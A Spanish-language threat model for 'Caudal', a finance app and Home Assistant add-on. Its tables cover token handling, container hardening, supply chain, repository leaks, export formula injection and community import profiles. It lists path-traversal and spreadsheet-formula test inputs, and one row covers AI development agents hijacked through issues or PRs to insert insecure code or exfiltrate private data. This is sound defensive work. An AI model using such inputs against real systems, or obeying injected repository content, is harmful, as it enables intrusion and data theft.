| SUP-1 | La consulta a Supervisor (`GET http://supervisor/services/mqtt` con `Authorization: Bearer $SUPERVISOR_TOKEN`) abre una salida de red fuera de la lista de precios y maneja un secreto | B/A | Excepción explícita y cerrada: solo modo add-on, solo desde `app/mqtt/supervisor.py`, host literal `supervisor` (red interna de Supervisor, HTTP por diseño de HA), ruta literal `/services/mqtt`, método `GET`, sin redirecciones, 5 s por operación y 10 s en total (cabeceras y cuerpo; la resolución del nombre `supervisor` queda fuera y la acotan los tiempos del resolutor del sistema), respuesta ≤ 64 KiB validada con pydantic (`host` nombre o IP válidos, `port` 1–65535, `username`/`password` ≤ 256, `ssl` booleano). El host y el puerto del broker vienen de Supervisor, que es de confianza según §2; no hay ningún otro destino configurable. Solo se consulta si `mqtt_enabled` | test con transporte simulado (URL exacta, sin consulta en modo independiente ni con MQTT desactivado); CI:semgrep `caudal.supervisor-only-literal` | 5 |
| SUP-2 | Fuga de `SUPERVISOR_TOKEN` (logs, trazas, procesos hijo, respuestas) | B/A | Se lee una vez en el arranque y se elimina de `os.environ`, o se pasa un entorno filtrado explícito al proceso lector (con `spawn` hereda el entorno: el proceso que parsea ficheros hostiles **no** debe tener el token); nunca en logs ni en `audit_log`; cabecera `Authorization` excluida de cualquier registro de peticiones | test: el entorno del proceso lector no contiene `SUPERVISOR_TOKEN`; test de logs con token centinela | 3/5 |
| SUP-3 | ~~Acceso a la API de Core con `homeassistant_api: true`~~ | — | **No aplica (descartada por D-15 a)**: el add-on no tiene `homeassistant_api` ni consulta usuarios de HA; la regla semgrep `caudal.supervisor-only-literal` lo impide | CI:semgrep | — |
| ING-S3 | ~~Token de reclamación del primer administrador (`claim`)~~ | — | **No aplica (descartada por D-15 a)**: los administradores iniciales vienen de la opción `admins` del add-on | — | — |
| MQT-T1 | Mensajes entrantes manipulados (comandos, `homeassistant/status`) | B/M | Caudal no se suscribe a temas de comando; solo a `homeassistant/status` para republicar descubrimiento y estados, como mucho una vez por minuto y solo si el valor es `online` | test | 5 |
| MQT-I2 | Mensajes retenidos que permanecen en el broker tras desinstalar | M/B | `retain` solo en los mensajes de configuración de descubrimiento, nunca en los estados (`caudal/<install_id>/<key>/state`); al desactivar un sensor o MQTT, o al borrar un titular, publicar configuración vacía retenida para retirarlo | test (criterio 5.4c de SPEC) | 5 |
| MQT-T2 | Tráfico en claro hacia el broker | B/M | En add-on, red interna de Supervisor; TLS si Supervisor lo indica | revisión | 5 |

### 4.8 Contenedor (add-on e imagen independiente)

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| CON-E1 | Ejecución como root amplifica cualquier RCE | M/A | Usuario `caudal` UID/GID 10001 en imagen independiente; en add-on, D-04 aprobada: el punto de entrada arranca como root solo para `chown` de `/data` y baja a UID 10001 (`s6-setuidgid` o equivalente) antes de iniciar la aplicación; `CHOWN`, `SETUID`, `SETGID` solo en esa fase. El certificado TLS propio opcional (D-06) vive en `/data/tls/` (`0600`) y uvicorn escucha en un puerto > 1024, sin `NET_BIND_SERVICE` | CI:trivy config; CI:hadolint DL3002; test de imagen (`id -u` ≠ 0) | 5 |
| CON-E2 | Persistencia o modificación del código tras RCE | M/A | Sistema de ficheros de solo lectura salvo `/data`. **Excepción explícita**: `/tmp` como tmpfs en memoria (`rw,noexec,nosuid,nodev,size=64m`), porque `tempfile`, el volcado a disco de `python-multipart` (`SpooledTemporaryFile` > 1 MiB) y `multiprocessing` necesitan un directorio temporal escribible. No es persistente (desaparece al reiniciar), no entra en copias y no permite ejecutar; los ficheros subidos que se procesan siguen yendo a `/data/tmp` (SPEC §6). Bytecode precompilado en la imagen (`PYTHONDONTWRITEBYTECODE=1`) | test `docker run --read-only`; manual en add-on | 5 |
| CON-E3 | Capacidades y privilegios excesivos | B/A | Independiente: `--cap-drop ALL`, `--security-opt no-new-privileges:true`, sin `--privileged`. Add-on: sin `privileged`, `full_access`, `host_network`, `docker_api`, `hassio_api` (salvo lo implícito en `services`), `homeassistant_api: false` (definitivo: D-15 a), `auth_api: false`, `map` vacío, `apparmor: true` con perfil propio, `panel_admin: false` (D-11; la autorización la hace Caudal, ING-E1), sin opciones `ssl`/`certfile` (TLS lo pone HA) | CI:trivy config; revisión de `config.yaml` | 5 |
| CON-T1 | Imagen base con vulnerabilidades o modificada | M/A | Base `python:3.12-slim` (o base de HA) fijada por digest; construcción multi-etapa sin compiladores en la final; Trivy en cada build y cada noche | CI:trivy image | 5 |
| CON-I1 | Permisos laxos en `/data` (BD, clave, claves de API, certificado) | M/M | `umask 077`; `caudal.db`, `secret.key`, `provider_keys.json` (D-16) y `tls/*` `0600`; `/data/tmp` `0700`; al arrancar, los ficheros de claves propios (fichero normal, del mismo usuario, con un solo nombre) vuelven a `0600` por descriptor y con aviso (`W_KEYS_MODE_FIXED`); lo que no se puede reparar se avisa o se rechaza | test | 1/5 |
| CON-D1 | Copia de SQLite inconsistente o sin base de datos; actualización que la deja a medias | M/M | `backup: cold` sin excluir la base (el Supervisor para el add-on unos instantes en cada copia: parada breve y aceptada); copia verificada antes de migrar (`/data/pre-migration/`, `0700`/`0600`, sin seguir enlaces, con comprobación previa de espacio, `E_PREMIGRATION_SPACE`) repuesta si la migración falla; `E_DB_MISSING` si hay claves y no base | `tests/integration/test_backup_restore_data.py`, `tests/db/test_premigrate.py` | 5 |
| CON-D2 | **Corregido en 1.0.0rc2** (fallo de 1.0.0rc1): la copia de Home Assistant excluía `caudal.db` (el patrón casa desde la derecha de la ruta) y restaurarla arrancaba vacío | A/A | Sin exclusión de la base; `E_DB_MISSING`; test de los patrones contra las rutas completas | `tests/packaging/test_addon.py` | 5 |
| CON-I3 | Claves perdidas con la base presente: se crearían otras sin aviso y dejarían sin efecto contraseñas y valores derivados | B/M | No se arranca si hay usuarios o claves de proveedor y falta `secret.key` o `pepper.key` (`E_KEYS_MISSING`) o no es la que se usó con la base (`E_KEYS_MISMATCH`; la base guarda un SHA-256 con prefijo de dominio de cada clave (no un HMAC, para que no pueda coincidir con el prehash de una contraseña), nunca la clave, desde el primer arranque con 1.0.0rc3); claves nuevas solo con `accept_new_keys` / `CAUDAL_ACCEPT_NEW_KEYS`, que además borran todas las sesiones (auditado, `W_SESSIONS_REVOKED`) y, mientras estén activos, avisan en cada arranque y a los administradores en pantalla | `tests/db/test_premigrate.py`, `tests/api/test_rc3_round2.py`, `tests/api/test_rc3_round3.py`, `tests/api/test_rc3_round4.py` | 5 |
| CON-I4 | La copia previa a migrar conserva datos borrados (usuarios, hashes, movimientos) | M/M | Solo la última; se borra 30 días después del primer arranque correcto; `pre-migration/*` fuera de las copias de HA; el borrado total la elimina junto con `snapshot/` (tras vaciar el `-wal`), y si no puede lo reintenta en cada arranque y a diario; en el add-on la `snapshot/` heredada de 1.0.0rc1 se borra tras un arranque correcto, `snapshot/*` queda fuera de las copias y el punto de entrada ya no restaura nada (una instantánea sin base de datos da `E_DB_MISSING`); permisos comprobados al arrancar. Volver a una copia revive usuarios, contraseñas y permisos antiguos (documentado). Residual: en la imagen independiente, una `snapshot/` de una copia en caliente interrumpida se queda (no se borra sola; solo `E_DB_MISSING` evita arrancar vacío), y en el add-on un `caudal.db.restoring` que dejara 1.0.0rc1 solo lo quita el borrado total. Borrado total: si una copia no se puede eliminar o la base está ocupada (el `-wal` no se vacía), se avisa (`E_WIPE_COPIES`) y se reintenta; el reintento solo borra lo escrito antes del borrado y los ficheros que quedaron entonces (nombre, inodo y fecha). Residual de reloj: en una carpeta que no se pudo listar, una copia anterior con fecha posterior al borrado (reloj adelantado y luego corregido) se queda, y una instantánea de Docker tomada durante el borrado puede terminar después con datos anteriores | `tests/db/test_premigrate.py`, `tests/api/test_rc3_round1.py`, `tests/api/test_rc3_round4.py` | 5 |
| CON-I2 | Secretos en capas de la imagen o variables de entorno | B/A | Ningún secreto en la imagen; `secret.key` generado en el primer arranque en `/data`; `.dockerignore` excluye `private/`, `data/`, `.env*`, `.git` | CI:trivy (secretos) sobre la imagen; CI:gitleaks | 5 |

### 4.9 Cadena de suministro

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| SUM-T1 | Dependencia Python comprometida o con typosquatting | M/A | `uv.lock` con hashes; instalación con `uv sync --frozen` (y `--require-hashes` al exportar); dependencias mínimas y revisadas al añadirlas; Renovate con antigüedad mínima de 7 días y agrupación | CI:pip-audit; revisión de cada PR de dependencias | 0/1 |
| SUM-T2 | JS de terceros (HTMX, Alpine CSP, Chart.js) alterado | M/A | Vendorizados en `app/web/static/vendor/` (ruta propuesta; SPEC no la fija) con versión y SHA-256 en un fichero `CHECKSUMS` junto a ellos; script de CI que verifica el hash contra el tarball oficial de npm; nunca CDN | CI (verificación de hashes) | 5 |
| SUM-T3 | Workflow de GitHub Actions comprometido (acción de terceros, `pull_request_target`, inyección de expresiones) | M/A | Acciones fijadas por SHA; `permissions: contents: read` por defecto; sin `pull_request_target`; `persist-credentials: false`; sin secretos en jobs de PR; análisis con `zizmor` y `actionlint` | CI:zizmor | 0 (al crear el primer workflow) |
| SUM-S1 | Imagen publicada suplantada | B/A | Firma keyless con cosign (OIDC de GitHub) en GHCR; atestaciones de procedencia (SLSA) y SBOM; documentación de verificación para el usuario | manual en cada release | 5/6 |
| SUM-R1 | Cambio malicioso o erróneo integrado sin revisión | M/A | Protección de rama `main`: PR obligatorio, CI en verde, revisión; commits firmados; CODEOWNERS en `app/imports`, `app/auth`, `app/api`, `app/prices`, `app/web`, `app/ha`, `app/db`, `docker/`, `addon/`, `.github/`, `profiles/community/` (§4.12), `.semgrep/`, `.gitleaks.toml`, `pyproject.toml`, `uv.lock` | configuración del repositorio | 0 |
| SUM-E1 | Agente de IA en desarrollo manipulado por contenido externo (issue, PR, fichero de terceros) para introducir código inseguro o exfiltrar datos de `private/` | M/A | Revisión obligatoria del agente `seguridad` y humana; los agentes no leen issues/PR de terceros con `private/` accesible; ningún token con permisos de escritura en sesiones que procesan contenido externo | revisión | todas |

### 4.10 Repositorio público

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| REP-I1 | Ficheros reales de `private/` o derivados (importes, nombres, cabeceras, estructuras) entran en un commit | M/A (crítico) | `private/` en `.gitignore`; `gitleaks protect --staged` (o `gitleaks git --pre-commit --staged` en versiones ≥ 8.19) en pre-commit; **lista de términos local** `private/denylist.txt` (nunca versionada) con nombres de entidades, titulares, cabeceras y fragmentos de importes reales, comprobada por un hook local sobre el diff preparado; revisión del agente `seguridad` | CI:gitleaks (historial completo); hook local; revisión | todas |
| REP-I2 | Un fichero real dejado por error en `demo/` (o en `tests/`) acaba versionado: las excepciones `!demo/**/*.csv` y `!demo/**/*.xlsx` de `.gitignore` lo permiten, igual que `git add -f` | M/A | La salida del generador (`demo/output/`) no se versiona (`.gitignore`): CI ejecuta `demo/generate.py` con semilla fija en un directorio temporal y los tests corren contra esa salida. Solo se versionan el código del generador, los perfiles inventados de `demo/profiles/` y `demo/expected/pp_reference.json` (cifras de referencia obtenidas abriendo la **demo** en Portfolio Performance, nunca datos de `private/`; revisión obligatoria del agente `seguridad`). Recomendación: quitar `!demo/**/*.csv` y `!demo/**/*.xlsx` de `.gitignore`, porque ya no hay ficheros de datos versionados en `demo/`, y añadir a CI una comprobación que falle si se versiona cualquier `.csv`, `.xls`, `.xlsx`, `.xml`, `.ods` o `.pdf`. Única excepción: las muestras de texto de los perfiles comunitarios (COM-I2), solo `.csv`/`.html`/`.txt` dentro de `profiles/community/`; nunca binarios (más restrictivo que SPEC §6.5, D-21) | CI (comprobación de extensiones versionadas); revisión | 0/1 |
| REP-I3 | Metadatos que revelan identidad: autor en `docProps/core.xml` de XLSX, EXIF de capturas, correo personal en commits | M/M | El generador (agente `apoyo`) fija `creator` y `lastModifiedBy` de `docProps/core.xml` a "Caudal demo" y fechas fijas; capturas solo con datos de demo y sin metadatos; commits con correo `noreply` de GitHub | test del generador; revisión | 0/5 |
| REP-I4 | Datos personales en issues, logs pegados o capturas de usuarios | A/M | Plantillas de issue con aviso; logs sin datos personales (LCE-I1) para que pegarlos sea seguro; `SECURITY.md` ya lo indica | revisión | 5 |
| REP-I5 | Secretos (tokens, claves) en el repositorio | B/A | gitleaks con reglas por defecto + propias; GitHub secret scanning y push protection activados | CI:gitleaks | 0 |
| REP-T1 | Perfiles de entidades reales aportados por la comunidad | M/M | D-09 resuelta (2026-12-20): **se aceptan** en el catálogo `profiles/community/` (SPEC §6.5, `CONTRIBUTING.md`), separado de `demo/profiles/` (que sigue siendo solo inventado). Lo que sigue prohibido: muestras reales o «anonimizadas», datos personales y cualquier cosa derivada de `private/`. Amenazas y medidas en §4.12 | ver §4.12 | 0/3 |
| REP-I6 | Fuga ya publicada | B/A | Procedimiento: rotar lo que sea secreto, reescribir historial (`git filter-repo`), forzar push, pedir a GitHub purga de caché y referencias de PR; asumir que el dato es público | documento de respuesta (fase 6) | 6 |

### 4.11 Logs, copias de seguridad y exportaciones

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| LCE-I1 | Logs con importes, nombres, ISIN, nombres de fichero o **cabeceras de ficheros reales** (los logs del add-on se ven en HA y se pegan en issues) | A/A | Política: en logs solo ids internos, recuentos, tipos de error y duraciones. Prohibido registrar valores de celda, cabeceras, nombres de fichero, ISIN, nombres de titulares/cuentas. pydantic con `hide_input_in_errors=True` en todos los modelos que validan datos de usuario; tracebacks con `locals` desactivados; log de acceso de uvicorn sin query string | test que importa un fichero de demo con valores centinela y comprueba que no aparecen en los logs capturados; CI:semgrep `caudal.no-sensitive-log` | 1 |
| LCE-T1 | Inyección en logs (CR/LF) | B/B | Formato estructurado (JSON) con escape | test | 1 |
| LCE-I2 | Copias de seguridad de HA contienen la BD (y las claves de API, D-16) en claro | M/A | D-01 aprobada: Caudal no cifra; se documenta que la protección depende de las copias cifradas de HA (cifrado por defecto en las copias automáticas desde HA 2025.1, **[V]**) y del cifrado de disco (FileVault, LUKS, BitLocker) en modo independiente. La restauración se hace copiando `/data` (decisión del 2026-12-20), así que quien tenga la copia tiene todo | manual; documentación | 5 |
| LCE-I3 | Exportación completa (CSV/JSON) descargada en claro (D-03 rechazada: no hay exportación cifrada) | M/A | Compensaciones: `POST /export/data` (nunca `GET`, no queda en historial ni en `Referer`), `A+R` (en Ingress, confirmación escrita, ING-E3); aviso previo obligatorio en la página de exportación («el fichero contiene todos tus datos financieros y descripciones de movimientos, sin cifrar; guárdalo en un disco cifrado y bórralo cuando no lo necesites»); `audit_log` `export.data`; `Content-Disposition: attachment` con nombre fijo; `Cache-Control: no-store`; límite de frecuencia; nunca incluye claves de API, `secret.key`, hashes de contraseñas, sesiones ni `audit_log`. Riesgo residual R-12. Incluye depósitos, enlaces de intereses y reglas de retención; toda tabla está en la exportación o en `EXPORT_EXCLUDED` (`tests/api/test_rc3_export_tables.py`) | test | 5 |
| LCE-I4 | Descripciones de movimientos y contrapartes (§4.13) en logs, errores de importación o `audit_log` | A/A | Igual que LCE-I1: prohibido registrar descripciones, conceptos, contrapartes, categorías asignadas o reglas; los errores de categorización solo llevan id de regla y de fila | test con centinelas; CI:semgrep `caudal.no-sensitive-log` ampliada con `description`, `concept`, `counterparty`, `category`, `rule` | 3 |
| LCE-T2 | Inyección de fórmulas en CSV/XLSX exportados | M/M | Toda celda de texto que empiece por `=`, `+`, `-`, `@`, `\t`, `\r` o `\n` se prefija con `'`; los números se exportan como números, no como texto; CSV con BOM UTF-8 y comillas en todos los campos de texto | test + hypothesis | 5 |
| LCE-T3 | Restauración de una copia/exportación manipulada | B/A | La importación de una exportación pasa por los mismos validadores que cualquier fichero; nunca `pickle` ni restauración de SQLite arbitrario sin validar esquema e `PRAGMA integrity_check` | test | 5 |
| LCE-I5 | `movement_match.original` (fase 7) conserva la línea absorbida entera (importe, descripción, contraparte, `external_id`) después de borrarla de `movement`: la copia viaja en la exportación completa, en las copias de seguridad y sobrevive a un `downgrade` solo hasta que borra la tabla | M/M | `original` validado (`MatchOriginal`, `extra="forbid"`, lista cerrada de columnas, ≤ 8 KiB con CHECK `json_valid`); exportación solo `A+R` (LCE-I3) y su aviso menciona las líneas absorbidas; nunca en logs ni `audit_log` (solo ids); borrado total («wipe») vacía `movement_match` primero; `downgrade` de 0008 documentado como pérdida de las líneas absorbidas | test de la exportación; revisión | 7 |
| LCE-T4 | **XLSX generado a mano** (fase 8a, `app/reports/xlsx_writer.py`): un nombre de categoría o una contraparte rompe el XML de la hoja (inyección de elementos, p. ej. `<f>` o atributos), introduce caracteres que XML 1.0 no admite o el paquete lleva relaciones externas, fórmulas, macros o partes inesperadas | M/A | Generador mínimo sin dependencias: cinco partes fijas (sin `sharedStrings`, estilos, `externalLinks`, `vbaProject` ni `calcChain`), una hoja con cadenas en línea (`inlineStr`) y números `<v>` escritos con `format(Decimal, "f")`; texto escapado (`&`, `<`, `>`, CR como `&#13;`) y caracteres ilegales de XML 1.0 eliminados; ningún dato en atributos (solo referencias de celda calculadas); prefijo `'` de LCE-T2 antes de escribir; nombre de fichero fijo `caudal-<informe>-<aaaammdd>.<csv\|xlsx>` con `<informe>` de lista cerrada | test: el XLSX leído con el lector propio de Caudal da las mismas celdas que el CSV y no contiene `<f>`, macros ni relaciones externas; textos inventados con `=`, `+`, `-`, `@`, tabulador, CR y LF | 8a |
| LCE-I6 | Un `viewer` descarga en CSV/XLSX agregados de ingresos y gastos, nombres de categorías y contrapartes de los informes (fase 8a, SPEC §14.1 n.º 13) | M/M | **Riesgo aceptado** (son datos que ya ve en pantalla); `GET /reports/export` = `V` (un `guest` recibe el 403 genérico); cada descarga deja `report.export` en `audit_log` con `{"report", "format", "rows"}`, nunca importes ni nombres; `Content-Disposition: attachment`, `Cache-Control: no-store`, `X-Content-Type-Options: nosniff` | test de niveles y de auditoría | 8a |
| LCE-I7 | **Datos del fichero en reposo en el borrador** (fase 8b, §14.1 n.º 20): `import_grid_row` guarda todas las filas leídas, también cabeceras y metadatos (números de cuenta, nombres de titulares) que nunca llegan al libro, hasta 24 h; las páginas libres de SQLite y el `-wal` conservan los datos borrados y viajan en las copias de HA; valores de celdas, texto pegado o de búsqueda en `audit_log`, logs o errores | M/M | Borrado en la misma transacción al confirmar, descartar y caducar (`drop_grid`), y en cascada con el lote; `state.grid` (nombres de hoja) se sustituye al confirmar y se vacía al descartar o caducar; fuera de la exportación completa (`_EXPORT_TABLES` solo lleva las huellas de `import_edit_tombstone`) y dentro del borrado total; copias previas a migrar: fuera de las copias de HA y borradas a los 30 días (CON-I4); `audit_log` y logs solo con ids, versión, recuentos y códigos; errores 400 sin `input` (`hide_input_in_errors`, `request_error` con `include_input=False`); páginas libres: recomendado `PRAGMA secure_delete=ON` y `wal_checkpoint(TRUNCATE)` tras purgar (§8.11, F10-B3) | `tests/api/test_grid_api.py::test_refused_requests_never_echo_the_input`, `test_export_and_wipe` y `test_cell_texts_are_not_in_the_full_export` (mismo fichero), criterio 11 de la fila 8b (centinelas) | 8b |
| LCE-R1 | Sin trazabilidad de cambios en datos | B/M | `audit_log` en BD (no en logs de stdout): `at`, `actor_kind`/`actor_id`, `action` de lista cerrada, `object_type`/`object_id`, `outcome` y `detail` JSON ≤ 2 KiB sin importes, nombres, alias ni contenido de ficheros; retención por defecto 730 días (`audit_retention_days`) | test | 1 |
| LCE-I8 | **Observaciones** de los movimientos y **grupos de contrapartes** (1.1, SPEC §16.2): texto libre del usuario que acaba en logs, auditoría, MQTT o vista de invitado, o claves con las que adivinar un texto | M/M | La observación (≤ 500 caracteres, sin caracteres de control) solo sale en la lista, el buscador y las exportaciones, con el prefijo de LCE-T2; la auditoría guarda el id y el nombre de la columna. Las claves de contraparte son HMAC con la clave de la instalación, nunca el texto; sus acciones se auditan sin claves ni nombres. La comparación de textos tiene topes (5.000 textos, 500.000 comparaciones, 200 textos por grupo) | `tests/api/test_movement_notes.py`, `tests/api/test_counterparties.py` | 1.1 |

### 4.12 Perfiles comunitarios en el repositorio (D-09, aceptada el 2026-12-20)

Los perfiles de entidades reales se aceptan como **perfiles comunitarios** en el catálogo
`profiles/community/<país>/<entidad>/<perfil>/` (SPEC §6.5, `CONTRIBUTING.md`), separado de
`demo/profiles/`, que sigue admitiendo solo formatos inventados. Un perfil de una entidad real
**no** es un hallazgo en sí mismo; sí lo son una muestra real o derivada de un extracto real y
cualquier cosa derivada de `private/`. La regla de `CLAUDE.md` no cambia: **nada derivado de
`private/`** (ni cabeceras, ni estructuras, ni nombres de entidades) puede entrar, tampoco como
perfil comunitario; los agentes de IA no redactan perfiles comunitarios.

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| COM-I1 | Un PR incluye datos personales en el perfil (IBAN o número de cuenta en `match.cells` o `ignore_rows`, nombres de titulares o contrapartes en `types.rules`, nombre del autor en comentarios YAML) | A/A | CI: validación estricta del perfil y de `meta.yaml` con el mismo validador de la app (`extra="forbid"`, límites de PER-D1/PER-T1) y el **detector de datos personales** de PER-I1 en modo estricto (cualquier hallazgo falla, sin confirmación; SPEC §6.5) (IBAN, ≥ 8 dígitos, NIF/NIE, correos, teléfonos, nombres propios frecuentes de una lista fija) sobre todas las cadenas **y los comentarios**; gitleaks con las reglas de §5.6; comentarios YAML prohibidos (el cargador los ignora pero el detector los lee del texto); revisión humana obligatoria por CODEOWNERS (mantenedor) y del agente `seguridad`; sin excepciones del detector dentro de la carpeta | CI; revisión | 3 |
| COM-I2 | Se adjunta un fichero de muestra real, «anonimizado» o derivado de un extracto real | A/A | Muestras **obligatoriamente inventadas**, con ISIN de prefijo ficticio `QZ` y sin IBAN válidos (SPEC §6.5). Límites **más restrictivos que SPEC §6.5** (que admite `sample.xls`/`xlsx`, ≤ 256 KiB y ≤ 500 filas): solo muestras de texto revisables en el diff (`.csv`, `.html`, `.txt`), ≤ 64 KiB y ≤ 50 filas; un binario no se puede revisar en el PR y arrastra metadatos (`docProps/core.xml` con autor, hojas ocultas, nombres definidos): si el formato real es XLS/XLSX, la muestra se versiona como especificación de texto y CI genera el binario en tiempo de test, como hace `demo/`. Detector de datos personales en modo estricto también sobre las muestras. Ningún detector distingue un importe real de uno inventado: la plantilla del PR exige declararlo y la revisión rechaza ante la duda | CI (extensiones, tamaño, prefijo `QZ`, detector); revisión | 3 |
| COM-T1 | Perfil malicioso o erróneo que falsea cifras: invierte signos (`invert`, `debit_credit` cruzado), mapea comisiones como aportaciones, ignora filas (`ignore_rows` demasiado amplio), deduplica de más o guarda precios `import` con precedencia | M/A | En la app, todo perfil comunitario entra como `unverified` (PER-S1) y solo un `admin` lo acepta tras la pantalla de verificación; la vista previa muestra mapeo y totales; coherencia de saldos fila a fila cuando el extracto trae saldo; en CI, cada perfil se prueba contra su muestra y los totales esperados se declaran en el PR (un cambio de signo cambia los totales y se ve en el diff) | CI; test; revisión | 3 |
| COM-S1 | Perfil que se apropia de ficheros de otra entidad (cabeceras de `match` genéricas, p. ej. solo «Fecha», «Importe») o que suplanta a uno existente con nombre parecido | M/A | `match` de un perfil comunitario exige especificidad mínima (al menos 3 cabeceras no genéricas, 2 cabeceras con una no genérica, 4 cabeceras distintas en una fila fija o 1 celda ancla no genérica; lista fija de cabeceras genéricas y sus variantes corrientes, que no cuentan; ampliada en 1.0.0rc6 porque muchos extractos solo llevan el nombre de la entidad como imagen); los perfiles del catálogo entran `unverified` y no se proponen hasta verificarlos con una prueba; CI cruza cada perfil con las muestras de **todos** los demás y falla si alguno coincide con una muestra ajena (en cada PR que toque el catálogo o `app/imports/`), y Caudal repite el cruce de lo descargado contra las muestras de la imagen (COM-D8); nombre único en la carpeta; `match` solo propone, nunca elige (PER-S1); la interfaz muestra origen «comunitario» y el SHA-256 | CI; test | 3 |
| COM-T2 | Una actualización de un perfil comunitario ya añadido cambia su semántica en silencio, o una versión publicada del catálogo llega envenenada (PR malicioso aceptado) | M/A | El perfil instalado guarda `catalog_sha256`; una versión nueva de Caudal con otra huella no lo sustituye: la pantalla lo indica y permite añadirla de nuevo, otra vez `unverified`, con el diff de claves; además del catálogo de la imagen firmada (SUM-S1), desde 1.0.0rc6 se puede descargar a petición (COM-D1 a COM-D7), sin sustituir nunca lo instalado; un perfil retirado del catálogo por seguridad se anuncia en las notas de versión y la pantalla marca las copias instaladas | test; revisión | 3 |
| COM-T3 | `ref` del catálogo (`<país>/<entidad>/<perfil>`) usado como ruta de fichero: path traversal hacia otros ficheros de la imagen o de `/data` | M/A | `POST /profiles/catalog/add` valida `ref` con `^[a-z0-9_-]{1,40}(/[a-z0-9_-]{1,40}){2}$` y además lo busca en el índice del catálogo construido al arrancar (diccionario `ref` → contenido); nunca se compone una ruta con él; `catalog_ref` en BD solo como texto | test con `../`, rutas absolutas, `%2e%2e` y Unicode | 3 |
| COM-E1 | El perfil o la muestra explotan el validador o los lectores en CI (con permisos del workflow) | B/A | Mismos límites que en la app; el job de validación de PR corre con `permissions: contents: read`, sin secretos y sin `pull_request_target` (SUM-T3) | CI:zizmor | 1 |
| COM-I3 | Un perfil comunitario coincide con un formato que el mantenedor tiene en `private/` y alguien (o un agente) lo "mejora" con lo que ve en sus ficheros | M/A | Los agentes nunca editan la carpeta comunitaria; el hook local de `private/denylist.txt` (REP-I1) se ejecuta también sobre esta carpeta: si una cabecera de un perfil comunitario aparece en la lista, el commit se bloquea y decide el mantenedor a mano, sin que ningún agente vea el diff junto a `private/` | hook local; revisión | 0 |
| | Desde 1.0.0rc6 (decisión del mantenedor del 2026-12-25), el mantenedor puede aportar los perfiles que usa con sus entidades: los entrega él, sin datos personales; un agente solo prepara la carpeta con una muestra inventada y no mira `private/`; el hook de `private/denylist.txt` sigue aplicándose y, si bloquea, decide el mantenedor | | | |
| COM-P1 | «Preparar para la comunidad» (`GET/POST /profiles/{id}/community`, solo `admin`, CSRF) saca datos de la instalación, o la muestra que genera ejecuta una fórmula al abrirla en una hoja de cálculo | M/M | Se genera **solo a partir del perfil** guardado y de un vocabulario fijo, nunca de ficheros ni movimientos; detector de datos personales en modo estricto (con los nombres de los titulares) sobre perfil y `meta.yaml`, y el control completo de la carpeta; una celda que empiece como fórmula (`=`, `+`, `-`, `@`, TAB, CR; las cifras con signo pasan) impide generar (`ManualSample`) y falla CI (`E_COM_SAMPLE_FORMULA`, también tras `;`, `,`, `|`, tabulador o salto de línea dentro de la celda, entre comillas, con signos de ancho completo o repartida entre celdas por unas comillas sueltas, y en HTML también repartida entre etiquetas de una celda o de una de sus líneas); `sample.html` solo admite una tabla sencilla (`E_COM_SAMPLE_HTML`: lista cerrada de etiquetas y atributos, sin comentarios, declaraciones, instrucciones `<?` ni caracteres invisibles, tampoco escritos como entidad); la pantalla avisa de que lo que se envíe es público desde ese momento. Residual: una fórmula repartida entre celdas vecinas o filas seguidas de un CSV, que solo se une al abrirlo con otro separador; el detector no reconoce nombres de terceros o comercios escritos en las reglas | `tests/imports/test_community.py`, `tests/imports/test_catalog_ci.py`, `tests/api/test_community.py` | 8 |
| COM-R1 | Autoría y licencia de un perfil discutidas | B/B | DCO (`Signed-off-by`) en los PR; autor con correo `noreply` recomendado | CI (DCO) | 3 |

Estado tras la fase 3 (revisión del 2026-12-20): COM-I1, COM-I2, COM-S1, COM-T2, COM-T3, COM-E1 y
COM-R1 implementados (`app/imports/catalog.py`, `catalog_ci.py`, `scripts/check_community_profiles.py`,
`.github/workflows/community-profiles.yml` con `permissions: contents: read`, sin
`pull_request_target`, acciones fijadas por SHA y `persist-credentials: false`). `.github/CODEOWNERS`
existe desde el commit `1587f29` (COM-I1); solo surte efecto si la protección de `main` exige la
revisión de los propietarios del código, algo que no puede verificarse desde el repositorio. La pantalla de
verificación de PER-S1/COM-T1 es de la fase 5; `verify_profile` cambia el estado y exige una vista
previa de prueba limpia del mismo perfil (`trial=True`).

#### Descarga del catálogo a petición («Buscar perfiles nuevos», 1.0.0rc6)

Un administrador pulsa un botón y Caudal descarga de una dirección fija (`CATALOG_SOURCE` en
`app/community/fetch.py`: `raw.githubusercontent.com`, rama `main` del repositorio público)
`index.json`, `profile.yaml` y `meta.yaml`. Nunca las muestras. Decisión del mantenedor del
2026-12-25 (opción A): la autenticidad descansa en HTTPS y en el control de la cuenta de GitHub;
**no hay firma**. Todo lo descargado es hostil.

| Id | Amenaza | P/I | Medida | Verificación |
| --- | --- | --- | --- | --- |
| COM-D1 | Alguien controla el origen: cuenta de GitHub del mantenedor robada, PR malicioso aceptado o fallo de GitHub, y publica un perfil que falsea cifras o se hace pasar por una entidad | B/A | Nada se añade ni se sustituye solo: «Añadir» por perfil, entra `unverified` y no se propone hasta verificarlo con una prueba y su vista previa; una versión distinta se ofrece aparte y «Añadir» exige el SHA-256 que se vio en pantalla (un cambio entre ver y pulsar no cuela otro contenido); origen «Descargado de GitHub»; nombre que no choque con el de otro `ref`. Fuera del código: 2FA y ajustes del repositorio (`docs/RELEASE.md`) | `tests/api/test_catalog_fetch.py`, `tests/community/test_fetch.py`; los ajustes de GitHub no se pueden verificar desde el código |
